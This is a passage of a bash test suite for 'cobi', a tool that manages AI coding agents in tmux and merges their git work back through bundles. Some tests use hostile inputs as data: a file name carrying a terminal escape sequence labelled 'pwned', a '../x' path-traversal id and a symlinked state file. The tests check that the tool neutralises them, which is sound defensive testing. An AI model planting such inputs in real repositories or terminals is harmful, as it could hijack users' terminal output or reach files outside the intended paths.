# Next round: the agent works next to what you took, main moves, the agent merges it, you merge main.
sed -i 's/^6$/6agent/' "$CF/z"; git -C "$CF" commit -qam agent6
(cd "$tmp/other" && echo more > h && git add h && git commit -qm h && git push -q origin main)
: > "$tmp/rec.log"; FAKE_AGENT=1 rec cobi sync cf >/dev/null
git -C "$CF" fetch -q "$CF/cobi-main.bundle" +refs/remotes/origin/main:refs/remotes/host/main; git -C "$CF" merge -q host/main >/dev/null 2>&1; rm -f "$CF/cobi-main.bundle"
git merge -q origin/main >/dev/null 2>&1
cobi apply cf >/dev/null
check '[[ $(git diff --cached --name-only) == z && $(git diff --cached | grep -c "^[-+][^-+]") == 2 && $(cat z) == *6agent* ]]' "apply after a second sync: what you took before is not offered again"
git commit -qm cf2
# A real conflict: nothing changes, both ways are named. Your branch has line 8 its own way, the agent too.
sed -i 's/^8$/8mine/' z; git commit -qam mine8
sed -i 's/^8$/8agent/' "$CF/z"; git -C "$CF" commit -qam agent8
head=$(git rev-parse HEAD); applied=$(git rev-parse $REFCF/applied)
out=$(cobi apply cf 2>&1 || true)
check '[[ $out == *"would conflict in:"*"  z"* && $out == *"applies cleanly"* && $out == *"--here"* && $(git rev-parse HEAD) == $head && -z $(git status --porcelain) && $(git rev-parse $REFCF/applied) == $applied ]]' "dry run: a real conflict names the file and changes nothing"
# --agent: your branch goes to the agent as a bundle, the same way sync does it.
tree() { find "$CF/.git" -printf '%p %T@ %s\n' | sort; }
before=$(tree); : > "$tmp/rec.log"; rm -f "$tmp/rec.log.said"
rc=0; out=$(rec cobi apply cf --agent 2>&1) || rc=$?
check '[[ $rc != 0 && $out == *"did not start"*"cobi apply cf --agent"* && ! -e $tmp/rec.log.said ]]' "--agent: without an agent it still writes the bundle, says how to go on, and tells nobody"
check '[[ $(git bundle list-heads "$CF/cobi-branch.bundle") == "$(git rev-parse HEAD) HEAD" && $(git rev-parse $REFCF/synced) == $(git rev-parse HEAD) ]]' "--agent: the bundle has your current branch, and is written down as handed over"
check '[[ $(tree) == "$before" && $(git rev-parse HEAD) == $head && -z $(git status --porcelain) ]]' "--agent: nothing in the clone's .git and nothing of yours was touched"
: > "$tmp/rec.log"; FAKE_AGENT=1 rec cobi apply cf --agent > "$tmp/out"
check '[[ $(cat "$tmp/rec.log.said") == *"git fetch /workspace/cobi-branch.bundle +HEAD:refs/remotes/host/branch && git merge host/branch"*"rm /workspace/cobi-branch.bundle"*"run the tests"*"ONE message for the whole branch"* ]] && grep -q "tmux send-keys.*Enter" "$tmp/rec.log" && grep -q "told the agent" "$tmp/out"' "--agent: tells the agent to merge it, resolve the conflicts and keep one commit message"
check '[[ $(cat "$tmp/rec.log.said") != *Docs-only* && ! -e $COBI_STATE/tasks/proj/cf/docs-merge ]]' "--agent: a conflict in code is no docs-only merge"
# The agent merges your branch and resolves; then apply goes through, with your own commits as handed over.
git -C "$CF" fetch -q "$CF/cobi-branch.bundle" +HEAD:refs/remotes/host/branch
git -C "$CF" merge -q host/branch >/dev/null 2>&1 || { sed -i '/^[<=>]\{7\}/d;/^8mine$/d' "$CF/z"; git -C "$CF" commit -qam resolve; }
rm -f "$CF/cobi-branch.bundle"
cobi apply cf >/dev/null
check '[[ $(git rev-parse $REFCF/applied) == $(git rev-parse $REFCF/agent) && $(git diff --cached --name-only) == z && $(cat z) == *8agent* && $(cat z) != *"<<<<"* ]]' "after --agent the apply is clean"
git commit -qm cf3
# An untracked file of yours where the agent adds one: it does not apply, and nothing may count as applied.
echo agent > "$CF/newf"; git -C "$CF" add newf; git -C "$CF" commit -qm newf; echo mine > newf
applied=$(git rev-parse $REFCF/applied)
if cobi apply cf >/dev/null 2>"$tmp/err"; then echo "FAIL, not refused: cobi apply cf"; exit 1; fi
check 'grep -q "^git: newf" "$tmp/err"' "apply that cannot apply shows git's error naming the file in the way"
check '[[ $(git rev-parse $REFCF/applied) == $applied && -z $(git diff --cached --name-only) && $(cat newf) == mine ]] && ! git rev-parse -q --verify $REFCF/pending >/dev/null' "apply that cannot apply (untracked file in the way) leaves applied and pending alone"
refused cobi apply cf --resolved
rm newf; cobi apply cf >/dev/null; git commit -qm cfnew
# Only Markdown files conflict: the agent is told to skip the tests and the reviewer; ls --json says so until the apply.
echo mine > notes.md; git add notes.md; git commit -qm mine-md
echo agent > "$CF/notes.md"; git -C "$CF" add notes.md; git -C "$CF" commit -qm agent-md
: > "$tmp/rec.log"; FAKE_AGENT=1 rec cobi apply cf --agent > "$tmp/out"
check '[[ $(cat "$tmp/rec.log.said") == "Docs-only merge (from cobi) of $(git rev-parse HEAD): "*"(notes.md)"*"Do not run the tests or the reviewer"* && -f $COBI_STATE/tasks/proj/cf/docs-merge ]] && grep -q "only Markdown files conflict" "$tmp/out"' "--agent: only .md conflicts, so no tests and no reviewer"
check '[[ $(front ls --json | jq -c "[.tasks[] | select(.docs_merge) | .id]") == "[\"cf\"]" ]]' "ls --json: docs_merge for that task only"
git -C "$CF" fetch -q "$CF/cobi-branch.bundle" +HEAD:refs/remotes/host/branch
git -C "$CF" merge -q host/branch >/dev/null 2>&1 || { echo both > "$CF/notes.md"; git -C "$CF" commit -qam resolve-md; }
rm -f "$CF/cobi-branch.bundle"; cobi apply cf >/dev/null; git commit -qm cfmd
check '[[ ! -e $COBI_STATE/tasks/proj/cf/docs-merge && $(cat notes.md) == both ]]' "apply ends the docs-only merge"
# A conflict in a file whose name the agent filled with escape sequences: listed, but never raw on your terminal.
e=$'x\e]0;pwned\ax'
echo 1 > "$CF/$e"; git -C "$CF" add -- "$e"; git -C "$CF" commit -qm esc; cobi apply cf >/dev/null; git commit -qm esc
echo mine > "$e"; git commit -qam esc-mine; echo agent > "$CF/$e"; git -C "$CF" commit -qam esc-agent
out=$(cobi apply cf 2>&1 || true)
check '[[ $out == *"would conflict in:"*"x\\033"* && $out != *$'"'"'\e'"'"'* && $out != *$'"'"'\a'"'"'* ]]' "a conflict in a file named with escape sequences is listed quoted, without them"
git reset -q --hard HEAD~1; cobi apply cf >/dev/null; git commit -qm esc-agent
refused cobi apply cf --bogus
refused cobi apply cf --agent --here
# --here: the markers go into your files, and --resolved checks for them.
sed -i 's/^9$/9mine/' z; git commit -qam mine9
sed -i 's/^9$/9agent/' "$CF/z"; git -C "$CF" commit -qam agent9
refused cobi apply cf --here
check '[[ -n $(git diff --name-only --diff-filter=U) && $(cat z) == *"<<<<<<<"* ]]' "--here puts the markers into your files"
git add z; out=$(cobi apply cf --resolved 2>&1 || true)
check '[[ $out == *"conflict markers are still in:"*"  z"* ]]' "--resolved refuses a staged file with markers"
printf '1\n2\n3\n4\n5main+agent\n6agent\n7\n8agent\n9both\n' > z; git add z
cobi apply cf --resolved >/dev/null; git commit -qm cf4
check '[[ $(cobi apply cf) == *"nothing new"* ]]' "--resolved after the markers are gone marks the work as applied"
echo x >> "$CF/z"; git -C "$CF" commit -qam x; printf 'Install\n=======\nmore\n' > "$CF/README.rst"; git -C "$CF" add README.rst; git -C "$CF" commit -qm rst2
sed -i 's/^1$/1mine/' z; git commit -qam m1; sed -i 's/^1$/1agent/' "$CF/z"; git -C "$CF" commit -qam a1
refused cobi apply cf --here
printf '1both\n2\n3\n4\n5main+agent\n6agent\n7\n8agent\n9both\nx\n' > z; git add z
check '[[ $(cobi apply cf --resolved) == *"marked as applied"* ]]' "--resolved ignores a line of ======= that is no conflict marker"
git commit -qm cf5
cobi rm cf --force >/dev/null
check '[[ -z $(git for-each-ref refs/task/proj/cf) ]]' "rm deletes the refs sync and --agent wrote"
git switch -q feature; git branch -qD cfbr

# Early warning: which files would conflict with origin/main and with the other tasks (lib/conflicts.sh). watch computes
# it, from your repo's copy of the agents' commits; ls only reads it.
(cd "$tmp/other" && git pull -q origin main && seq 6 > k && git add k && git commit -qm k && git push -q origin main)
git fetch -q origin; git switch -q -c warn origin/main
cobi new ka >/dev/null; cobi new kb >/dev/null; cobi new kc >/dev/null
KA=$(clone ka); KB=$(clone kb); KC=$(clone kc); TA=$COBI_STATE/tasks/proj/ka; TB=$COBI_STATE/tasks/proj/kb; TC=$COBI_STATE/tasks/proj/kc
sed -i 's/^2$/2ka/' "$KA/k"; git -C "$KA" commit -qam ka2
sed -i 's/^2$/2kb/' "$KB/k"; echo b > "$KB/only-b"; git -C "$KB" add only-b; git -C "$KB" commit -qam kb
echo c > "$KC/c"; git -C "$KC" add c; git -C "$KC" commit -qam kc
# Two rounds of the watch checks, as cobi watch runs them (each_task conflicts_check), without its loop. A task's
# branch is fetched by its own check, so the first round can still miss what a later task of it brings: the second finds it.
round() {
  bash -c 'set -euo pipefail; R=$1; STATE=$COBI_STATE; PROJECTS=$COBI_PROJECTS; STALE_MIN=20; TEST_MAX=600
    for m in core session review senior tester conflicts watch; do . "$R/lib/$m.sh"; done; each_task conflicts_check; each_task conflicts_check' _ "$R"
}
conf() { jq -c "$2" "$COBI_STATE/tasks/proj/$1/conflicts"; }
check '[[ $(front ls --json | jq -c "[.tasks[] | select(.id | test(\"^k[abc]$\")) | .conflicts]") == "[null,null,null]" && $(front ls | grep "^proj/ka ") =~ \ -$ ]]' "conflicts: null in ls --json and - in ls until watch has computed them"
FH=$(git rev-parse --git-path FETCH_HEAD); fh=$(cat "$FH" 2>/dev/null || true)
round
check '[[ $(conf ka .) == "{\"main\":[],\"tasks\":[{\"id\":\"kb\",\"files\":[\"k\"]}]}" && $(conf kb .) == "{\"main\":[],\"tasks\":[{\"id\":\"ka\",\"files\":[\"k\"]}]}" && $(conf kc .) == "{\"main\":[],\"tasks\":[]}" ]]' "conflicts: two tasks that edit the same line name that file, in both; a task that conflicts with nobody has empty lists"
check '[[ $(front ls --json | jq -c ".tasks[] | select(.id == \"ka\") | .conflicts.tasks") == "[{\"id\":\"kb\",\"files\":[\"k\"]}]" && $(front ls | grep "^proj/ka ") == *"kb:1" && $(front ls | grep "^proj/kc ") =~ \ -$ ]]' "conflicts: ls --json has them, ls shows kb:1, and - for the task without any"
check '[[ $(cat "$FH" 2>/dev/null || true) == "$fh" ]]' "conflicts: the fetches of the checks leave your FETCH_HEAD alone"
check '[[ -z $(git status --porcelain) && $(git rev-parse HEAD) == $(git rev-parse origin/main) ]] && ! git rev-parse -q --verify refs/task/proj/ka/agent >/dev/null' "conflicts: nothing of yours is touched, and the ref that senior, tester and apply read is not moved by the checks"
# origin/main moves, and the early warning follows only what you fetched.
(cd "$tmp/other" && git pull -q origin main && sed -i 's/^2$/2main/' k && git commit -qam k2 && git push -q origin main)
mt=$(stat -c %.9Y "$TA/conflicts"); before=$(git rev-parse origin/main)
round
check '[[ $(git rev-parse origin/main) == "$before" && $(conf ka .main) == "[]" && $(stat -c %.9Y "$TA/conflicts") == "$mt" ]]' "conflicts: cobi never fetches origin by itself, and with no sha changed the file is not recomputed"
git fetch -q origin; round
check '[[ $(conf ka .main) == "[\"k\"]" && $(conf kb .main) == "[\"k\"]" && $(conf kc .main) == "[]" && $(front ls | grep "^proj/ka ") == *"main:1 kb:1" ]]' "conflicts: after your fetch, the files that conflict with origin/main (ls: main:1 kb:1)"
# What was computed for a pair of commits is kept: another task's new commit costs its own pairs only.
kbsha=$(git rev-parse refs/task/proj/kb/watch)
sed -i "s/^\(.\{40\} $kbsha\) .*/\1 [\"cached\"]/" "$TA/conflicts.pairs"
echo c2 > "$KC/c2"; git -C "$KC" add c2; git -C "$KC" commit -qm kc2; touch -d '2 minutes ago' "$TC/conflicts.fetched"; round
check '[[ $(conf ka ".tasks[0].files") == "[\"cached\"]" && $(conf ka .main) == "[\"k\"]" && $(git rev-parse refs/task/proj/kc/watch) == $(git -C "$KC" rev-parse HEAD) ]]' "conflicts: a pair whose commits did not change is not computed again, though another task's commit changed the key"
# Agent work: fetched about once a minute, the cache follows the shas. A file named with escape sequences: no raw ones.
e=$'x\e]0;pwned\ax'
echo a > "$KA/only-b"; echo a > "$KA/$e"; git -C "$KA" add -A; git -C "$KA" commit -qm more
echo b > "$KB/$e"; git -C "$KB" add -- "$e"; git -C "$KB" commit -qm morekb
touch "$TA/conflicts.fetched" "$TB/conflicts.fetched"; round
check '[[ $(conf ka ".tasks[0].files | length") == 1 ]]' "conflicts: a branch is fetched only once a minute, the old result stays until then"
touch -d '2 minutes ago' "$TA/conflicts.fetched" "$TB/conflicts.fetched"; round
check '[[ $(conf ka ".tasks[0].files | length") == 3 && $(conf ka ".tasks[0].files[]") == *only-b* ]]' "conflicts: the new commits are seen after the fetch"
check '[[ $(front ls --json | printable; echo $?) == 0 && $(front ls) != *$'"'"'\e'"'"'* && $(front ls --json) != *\\u001b* ]]' "conflicts: file names with escape sequences come out quoted, never raw"
# What the file says is checked again when it is read: caps, bad ids, control characters, anything else is null.
jq -nc --arg long "$(head -c 500 /dev/zero | tr '\0' n)" '{main: ([$long] + [range(100) | "f\(.)"]), tasks: ([range(15) | {id: "t\(.)", files: ["x"]}] + [{id: "../x", files: ["y"]}, {id: "ok", files: []}])}' > "$TC/conflicts"
check '[[ $(front ls --json | jq -c ".tasks[] | select(.id == \"kc\") | .conflicts | [(.main | length), (.tasks | length), ([.main[] | length] | max), (.tasks[0].id)]") == "[30,10,120,\"t0\"]" ]]' "conflicts: at most 30 names of 120 characters and 10 tasks, bad ids dropped"
jq -nc '{main: ["a\u001b[31mb"], tasks: []}' > "$TC/conflicts"
check '[[ $(front ls --json | jq -c ".tasks[] | select(.id == \"kc\") | .conflicts.main") == "[\"a[31mb\"]" ]]' "conflicts: control characters are dropped from the names"
echo '{"main": 5' > "$TC/conflicts"
check '[[ $(front ls --json | jq -c ".tasks[] | select(.id == \"kc\") | .conflicts") == null && $(front ls | grep "^proj/kc ") =~ \ -$ ]]' "conflicts: a broken file reads as null"
echo '{"main":["s"],"tasks":[]}' > "$tmp/victim"; rm -f "$TC/conflicts"; ln -s "$tmp/victim" "$TC/conflicts"
check '[[ $(front ls --json | jq -c ".tasks[] | select(.id == \"kc\") | .conflicts") == null ]]' "conflicts: a symlinked file is not read"
rm -f "$TC/conflicts" "$TC/conflicts.key"; round
check '[[ $(conf kc .) == "{\"main\":[],\"tasks\":[]}" ]]' "conflicts: a task whose file is gone gets it again"
cobi rm kb --force >/dev/null; round
check '[[ $(conf ka .tasks) == "[]" && ! -e $TB ]]' "conflicts: a removed task is not listed any more"
cobi rm kc --force >/dev/null

# apply with conflicts hands your branch to the agent by itself (and starts it, when it does not run); the senior
# review is left out of that merge.
git reset -q --hard origin/main   # on warn, with the 2main of origin/main: ka's 2ka cannot apply
: > "$tmp/rec.log"; rm -f "$tmp/rec.log.said" "$tmp/rec.log.tmux"; head=$(git rev-parse HEAD)
FAKE_AGENT=1 rec cobi apply ka > "$tmp/out" 2>&1
check '[[ ! -e $TA/merge-only && $(cat "$tmp/rec.log.said") == "Merge the user'"'"'s branch"* ]]' "apply with conflicts in work the senior has not seen: no lighter review, the senior sees the merge too"
echo "$(git -C "$KA" rev-parse HEAD) 0" > "$TA/senior"   # no verdict line, or notes answered by a message of yours: "<tip> 0" is no pass
FAKE_AGENT=1 rec cobi apply ka >/dev/null 2>&1
check '[[ ! -e $TA/merge-only ]]' "apply with conflicts: a senior state of <tip> 0 without a pass of that commit (senior-ok): no lighter review"
echo "$(git -C "$KA" rev-parse HEAD) 0" > "$TA/senior"; git -C "$KA" rev-parse HEAD > "$TA/senior-ok"   # the senior passed the tip
touch "$KA/.task/asked"; touch -d '1 minute ago' "$TA/senior-ok"   # ... and you asked for more since
FAKE_AGENT=1 rec cobi apply ka >/dev/null 2>&1
check '[[ ! -e $TA/merge-only ]]' "apply with conflicts: a request of yours since the senior's pass is work it has not seen: no lighter review"
touch -d '1 hour ago' "$KA/.task/asked"; touch "$TA/senior-ok"   # the request is older than the pass
: > "$tmp/rec.log"; rm -f "$tmp/rec.log.said"
FAKE_AGENT=1 rec cobi apply ka > "$tmp/out" 2>&1
check '[[ $(git rev-parse HEAD) == "$head" && -z $(git status --porcelain) ]] && grep -q "would conflict in:" "$tmp/out" && grep -q "cobi apply ka applies cleanly" "$tmp/out" && grep -q "cobi apply ka --here" "$tmp/out"' "apply with conflicts: nothing of yours is changed, and it says what happens and how to do it yourself"
check '[[ $(cat "$tmp/rec.log.said") == "Merge (from cobi) of $head: Merge the user'"'"'s branch"*"git fetch /workspace/cobi-branch.bundle +HEAD:refs/remotes/host/branch && git merge host/branch"*"ONE message for the whole branch"* && $(git bundle list-heads "$KA/cobi-branch.bundle") == "$head HEAD" ]]' "apply with conflicts: does what --agent does at once, with no flag"
check '[[ $(cat "$TA/merge-only") == "$head" && $(git rev-parse refs/task/proj/ka/synced) == "$head" ]]' "apply with conflicts: marks the merge for a lighter review and writes down what was handed over"
check '[[ ! -e "$tmp/rec.log.tmux" ]]' "apply with conflicts: a running agent is not started again"
# The senior review: not for this merge, until you write to the agent or apply.
rm -f "$TA/senior"   # (it said LGTM on this tip above: that alone would keep it from being due)
KATIP=$(git -C "$KA" rev-parse HEAD); printf '{"sha":"%s","ship":true}' "$KATIP" > "$KA/.task/verdict.json"; echo 6 > "$TA/test-auto"; rm -f "$KA/.task/asked"
due_of() { T=$1 D=$2 SENIOR_AUTO_MAX=6 SENIOR_ROUNDS=2 TEST_AUTO_MAX=6 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; senior_due' _ "$R"; }
check '! due_of "$TA" "$KA"' "merge-only: the senior is not due for a merge of conflicts cobi handed over, though the reviewer said Ship and the tests are done"
rm "$TA/merge-only"; check 'due_of "$TA" "$KA"' "merge-only: ... and it is, without the mark (the test itself works)"
echo "$head" > "$TA/merge-only"; touch -d '1 minute ago' "$TA/merge-only"; touch "$KA/.task/asked"
check 'due_of "$TA" "$KA"' "merge-only: a message from you (.task/asked newer than the mark) brings the senior back"
touch "$TA/merge-only"; touch -d '1 minute ago' "$KA/.task/asked"
check '! due_of "$TA" "$KA"' "merge-only: an older message of yours does not"
# An apply ends the mark, and the Ship it held is not due for the senior any more (it is for work you took).
echo "$head" > "$TA/merge-only"; touch "$TA/merge-only"; touch -d '1 minute ago' "$KA/.task/asked"
T=$TA D=$KA bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/review.sh"; end_merge_only' _ "$R"
check '[[ ! -e $TA/merge-only && $(cat "$TA/senior-unreviewed") == "$KATIP" ]] && ! due_of "$TA" "$KA"' "merge-only: the apply ends it, and the senior does not start on the merge you just took"
# A new tmux server keeps the environment of what starts it for all its panes: the session is made without the
# hand-over's own variables and the project's coi config. One that exists is left alone.
mkdir -p "$tmp/envtmux"; printf '#!/bin/sh\nexit "${FT_SESSION:-1}"\n' > "$tmp/envtmux/tmux"; chmod +x "$tmp/envtmux/tmux"
mksession() {
  PATH=$tmp/envtmux:$PATH bash -c 'set -euo pipefail; R=$1; out=$2; for m in core tmux; do . "$R/lib/$m.sh"; done
    new_agents_session() { echo "START_DETACHED=${START_DETACHED-unset} COI_CONFIG=${COI_CONFIG-unset} SENIOR=${COI_SENIOR_CONFIG-unset} TEST=${COI_TEST_CONFIG-unset}" > "$out"; }
    export START_DETACHED=1 COI_CONFIG=a COI_SENIOR_CONFIG=b COI_TEST_CONFIG=c
    ensure_agents_session
    echo "after: START_DETACHED=$START_DETACHED COI_CONFIG=$COI_CONFIG" >> "$out"' _ "$R" "$tmp/ns-env"
}
rm -f "$tmp/ns-env"; mksession
check '[[ $(head -1 "$tmp/ns-env") == "START_DETACHED=unset COI_CONFIG=unset SENIOR=unset TEST=unset" && $(tail -1 "$tmp/ns-env") == "after: START_DETACHED=1 COI_CONFIG=a" ]]' "a new agents session starts without START_DETACHED and the coi config, which the command itself keeps"
rm -f "$tmp/ns-env"; FT_SESSION=0 mksession
check '[[ $(cat "$tmp/ns-env") == "after: START_DETACHED=1 COI_CONFIG=a" ]]' "an agents session that exists is left alone"
# The review gate does not take the hand-over for a message of yours.
gate_in() { printf '{"prompt":"%s"}' "$1" | gate reset; }
rm -f "$RG/.task/asked"; : > "$RG/.task/gated"; gate_in "Merge (from cobi) of $side: merge it"
check '[[ ! -e $RG/.task/gated && ! -e $RG/.task/asked ]]' "review-gate: a merge of conflicts from cobi re-arms the gate, and is no new request of yours"
gate_in "please also fix the docs"
check '[[ -e $RG/.task/asked ]]' "review-gate: a message of yours still is one"
rm -f "$RG/.task/asked"
# The agent is not running: cobi starts it (cobi start --resume, a window in the agents tmux), waits, then hands over.
git -C "$KA" rev-parse HEAD > "$TA/senior-ok"
rm -f "$KA/cobi-branch.bundle"; : > "$tmp/rec.log"; rm -f "$tmp/rec.log.said" "$tmp/rec.log.tmux" "$tmp/up"
FAKE_STATE=FROZEN FAKE_UP=$tmp/up refused rec env -u COBI_NO_COI "$R/bin/cobi" apply ka
check '[[ ! -e $tmp/rec.log.tmux ]]' "apply with conflicts: a frozen container is not started again by a hand-over"
FAKE_UP=$tmp/up rec env -u COBI_NO_COI "$R/bin/cobi" apply ka > "$tmp/out" 2>&1 || { cat "$tmp/out"; echo "FAIL: apply could not start the agent"; exit 1; }
check 'grep -q "^tmux -L cobi has-session -t agents" "$tmp/rec.log.tmux" && grep -q "^tmux -L cobi new-window -d -t agents: -n proj/ka -e COI_CONFIG=.* coi shell -w $KA --slot 1 --resume$" "$tmp/rec.log.tmux" && ! grep -q "new-session" "$tmp/rec.log.tmux"' "apply with conflicts, agent not running: starts it like cobi start --resume, in a window of the agents session"
check '[[ $(cat "$tmp/rec.log.said") == "Merge (from cobi) of $head: "* && $(<"$tmp/out") == *"starting it"*"told the agent to merge it"* ]]' "... waits until Claude runs, then sends the merge message"
check 'grep -q "tmux send-keys.*Enter" "$tmp/rec.log"' "... through the same tmux paste as say"
git reset -q --hard origin/main; git switch -q feature; git branch -qD warn
cobi rm ka --force >/dev/null
check '[[ -z $(git for-each-ref refs/task/proj/ka refs/task/proj/kb refs/task/proj/kc) ]]' "rm deletes the refs of the early warning tasks"

# The committed contract files: written again on request, and always checked against the same shapes.
[[ -z ${COBI_FIXTURES:-} ]] || { mkdir -p "$R/tests/contract"; cp "$tmp"/contract/* "$R/tests/contract/"; }
fx=$R/tests/contract
check 'jq -e "$LS_SHAPE" "$fx/ls.json" >/dev/null' "tests/contract/ls.json has the contract's shape"
check 'jq -es "$EVENT_SHAPE" "$fx/events.jsonl" >/dev/null && [[ $(jq -r .kind "$fx/events.jsonl" | sort -u | tr "\n" " ") == "activity audit state " ]]' "tests/contract/events.jsonl has all three kinds in the contract's shape"
check 'cmp -s "$tmp/contract/peek.txt" "$fx/peek.txt"' "tests/contract/peek.txt is what peek prints"
check 'jq -es "length == 2 and all(.[]; $TOP_SHAPE)" "$fx/top.jsonl" >/dev/null' "tests/contract/top.jsonl has the contract's shape"
# `cobi tmux` and window 1: a copy of cobi (it writes bin/cobi-tui), a fake go (writes the -o file, or fails) and a
# fake tmux that logs every call.
r=$tmp/r; mkdir -p "$r/bin" "$r/cmd/cobi-tui" "$tmp/ft" "$tmp/goroot/bin"
cp "$R/bin/cobi" "$r/bin/"; cp -r "$R/lib" "$R/tmux" "$R/coi" "$R/go.mod" "$R/go.sum" "$r/"; cp "$R"/cmd/cobi-tui/*.go "$r/cmd/cobi-tui/"
touch -d '2 hours ago' "$r/go.mod" "$r/go.sum" "$r"/cmd/cobi-tui/*.go
mkdir -p "$COBI_STATE/tmux/tmux-sensible" "$COBI_STATE/tmux/tmux-yank"   # plugins "already fetched"
cat > "$tmp/goroot/bin/go" <<'EOF2'
#!/bin/sh
echo "go GOTOOLCHAIN=$GOTOOLCHAIN $*" >> "$FAKELOG"
if [ -n "$FAKE_GO_FAIL" ]; then echo "# cobi/cmd/cobi-tui"; echo "main.go:1:1: boom"; exit 1; fi
while [ $# -gt 0 ]; do [ "$1" = -o ] && out=$2; shift; done
printf '#!/bin/sh\necho "tui COBI_BIN=$COBI_BIN" >> "$FAKELOG"\ni=0; until grep -q display-message "$FAKELOG" || [ $i -ge 100 ]; do sleep 0.1; i=$((i+1)); done\n' > "$out"; chmod +x "$out"
EOF2
cat > "$tmp/ft/tmux" <<'EOF2'
#!/bin/sh
echo "tmux $*" >> "$FAKELOG"
case "$*" in
  *has-session*) exit "${FT_HAS:-1}" ;;
  *list-windows*) [ -z "$FT_WINDOWS" ] || printf '%s\n' "$FT_WINDOWS" ;;
  *display-message*) exit "${FT_PANE:-1}" ;;   # is the pane still there
  *display*) echo "$tmp/sock" ;;
esac
exit 0
EOF2
chmod +x "$tmp/goroot/bin/go" "$tmp/ft/tmux"
export FAKELOG=$tmp/fake.log FT_WINDOWS=
# A PATH with Go taken out (the dirs that have it are linked without it).
mkdir "$tmp/nogo"; nogopath=$tmp/nogo
for d in ${PATH//:/ }; do
  if [[ -x $d/go ]]; then for f in "$d"/*; do [[ ${f##*/} == go ]] || ln -sf "$f" "$tmp/nogo/"; done; else nogopath+=:$d; fi
done
ctmux() { : > "$FAKELOG"; env -u TMUX PATH=$tmp/ft:$PATH COBI_GOROOT=$tmp/goroot "$@" "$r/bin/cobi" tmux 2>&1; }
newsess() { grep -E 'new-(session|window)' "$FAKELOG"; }

out=$(ctmux env)
check 'grep -q "^go GOTOOLCHAIN=local build -o $r/bin/cobi-tui.tmp ./cmd/cobi-tui" "$FAKELOG" && [[ -x $r/bin/cobi-tui && ! -e $r/bin/cobi-tui.tmp ]]' "tmux: a missing cobi-tui is built (no toolchain download)"
check '[[ $(newsess) == *"watch --tui; tmux kill-window"* ]] && ! grep -q split-window "$FAKELOG"' "tmux: window 1 runs the TUI, without the audit pane"
check '[[ $(grep -c "watch --tui" "$FAKELOG") == 1 ]]' "tmux: one window runs the TUI and its checks, nothing else starts them"
out=$(ctmux env)
check '! grep -q "^go " "$FAKELOG" && [[ $out != *building* && $(newsess) == *"watch --tui"* ]]' "tmux: a fresh cobi-tui is not built again"
touch -d '1 hour ago' "$r/bin/cobi-tui"
out=$(ctmux env)
check '! grep -q "^go " "$FAKELOG"' "tmux: sources older than the binary: no build"
touch "$r/cmd/cobi-tui/view.go"
out=$(ctmux env)
check 'grep -q "^go " "$FAKELOG" && [[ $out == *"building cobi-tui"* ]]' "tmux: a changed source rebuilds cobi-tui"
touch -d '2 hours ago' "$r/cmd/cobi-tui/view.go"; touch -d '1 hour ago' "$r/bin/cobi-tui"; touch "$r/go.sum"
out=$(ctmux env)
check 'grep -q "^go " "$FAKELOG"' "tmux: a changed go.sum rebuilds cobi-tui"
touch -d '2 hours ago' "$r/go.sum"
touch -d '1 hour ago' "$r/bin/cobi-tui"; touch "$r/go.mod"
out=$(ctmux env FAKE_GO_FAIL=1)
check '[[ $out == *"building cobi-tui failed (main.go:1:1: boom)"*"old watch"* && $(wc -l <<< "$out") == 2 ]] && [[ $(newsess) == *"watch; tmux kill-window"* && $(newsess) != *--tui* ]] && grep -q "split-window.* audit" "$FAKELOG" && [[ ! -e $r/bin/cobi-tui.tmp ]]' "tmux: a failed build says why in one line and falls back to watch + audit"
rm -f "$r/bin/cobi-tui"
out=$(ctmux env PATH=$tmp/ft:$nogopath COBI_GOROOT=$tmp/nogoroot)
check '[[ $out == *"no Go found"* && $(newsess) == *"watch; tmux kill-window"* && $(newsess) != *--tui* ]] && grep -q "split-window.* audit" "$FAKELOG" && [[ ! -e $r/bin/cobi-tui ]]' "tmux: no Go: one line, then watch + audit"
mkdir -p "$tmp/mise/shims"; printf '#!/bin/sh\necho shim >> "$FAKELOG"\n' > "$tmp/mise/shims/go"; chmod +x "$tmp/mise/shims/go"
out=$(ctmux env PATH=$tmp/ft:$tmp/mise/shims:$nogopath COBI_GOROOT=$tmp/nogoroot)
check '[[ $out == *"no Go found"* ]] && ! grep -q shim "$FAKELOG"' "tmux: a mise shim is not used as Go"
mkdir -p "$tmp/pathgo"; cp "$tmp/goroot/bin/go" "$tmp/pathgo/go"
out=$(ctmux env PATH=$tmp/ft:$tmp/mise/shims:$tmp/pathgo:$nogopath COBI_GOROOT=$tmp/nogoroot)
check 'grep -q "^go " "$FAKELOG" && ! grep -q shim "$FAKELOG" && [[ -x $r/bin/cobi-tui ]]' "tmux: Go on PATH is used when there is no COBI_GOROOT, past the shim"
check 'git -C "$R" check-ignore -q bin/cobi-tui' "bin/cobi-tui is ignored by git"

# Window 1 closed in a running server (ensure_watch), from outside tmux and inside the agents tmux.
rm -f "$r/bin/cobi-tui"
out=$(ctmux env FT_HAS=0 FT_WINDOWS=$'proj/login-fix\nother')
check 'grep -q "new-window -d -b -t agents:^ -n watch .*watch --tui" "$FAKELOG" && grep -q "^go " "$FAKELOG" && ! grep -q "new-session" "$FAKELOG" && ! grep -q split-window "$FAKELOG"' "tmux: window 1 gone, outside tmux: the TUI window comes back first, built if needed"
out=$(ctmux env FT_HAS=0 FT_WINDOWS=$'watch\nproj/login-fix')
check '! grep -q "^go \|new-window -d -b" "$FAKELOG"' "tmux: window 1 there: nothing is built or opened"
rm -f "$r/bin/cobi-tui"
out=$(ctmux env FT_HAS=0 FT_WINDOWS=none COBI_GOROOT=$tmp/nogoroot PATH=$tmp/ft:$nogopath)
check '[[ $out == *"no Go found"* ]] && grep -q "new-window -d -b -t agents:^ -n watch .*watch; tmux kill-window" "$FAKELOG" && grep -q "split-window.* audit" "$FAKELOG"' "tmux: window 1 gone, no Go: watch + audit come back"
: > "$FAKELOG"
env TMUX=/x/cobi,1,0 PATH=$tmp/ft:$PATH COBI_GOROOT=$tmp/goroot FT_WINDOWS=x "$r/bin/cobi" tmux >/dev/null 2>&1
check 'grep -q "new-window -d -b -t agents:^ -n watch .*watch --tui" "$FAKELOG" && [[ -x $r/bin/cobi-tui ]]' "tmux: inside the agents tmux: window 1 comes back with the TUI"
# The window's command: checks in the background, the TUI in front; both end together.
: > "$FAKELOG"
